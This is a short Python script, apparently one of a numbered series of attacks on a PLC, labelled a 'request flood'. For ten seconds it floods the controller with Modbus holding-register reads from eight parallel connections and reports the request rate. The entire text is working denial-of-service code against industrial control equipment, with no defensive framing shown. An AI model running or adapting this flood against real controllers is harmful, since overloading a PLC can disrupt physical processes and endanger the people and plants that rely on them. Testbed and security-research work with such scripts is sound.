"""Attack 5: request flood. Hammer the PLC with reads from several connections."""
import threading
import time

from common import connect

SECONDS, THREADS = 10, 8
sent = [0] * THREADS


def worker(i: int) -> None:
    c = connect()
    end = time.time() + SECONDS
    while time.time() < end:
        c.read_holding_registers(0, count=100, slave=1)
        sent[i] += 1


ts = [threading.Thread(target=worker, args=(i,)) for i in range(THREADS)]
[t.start() for t in ts]
[t.join() for t in ts]
print(f"sent {sum(sent)} requests in {SECONDS}s ({sum(sent)//SECONDS}/s)")
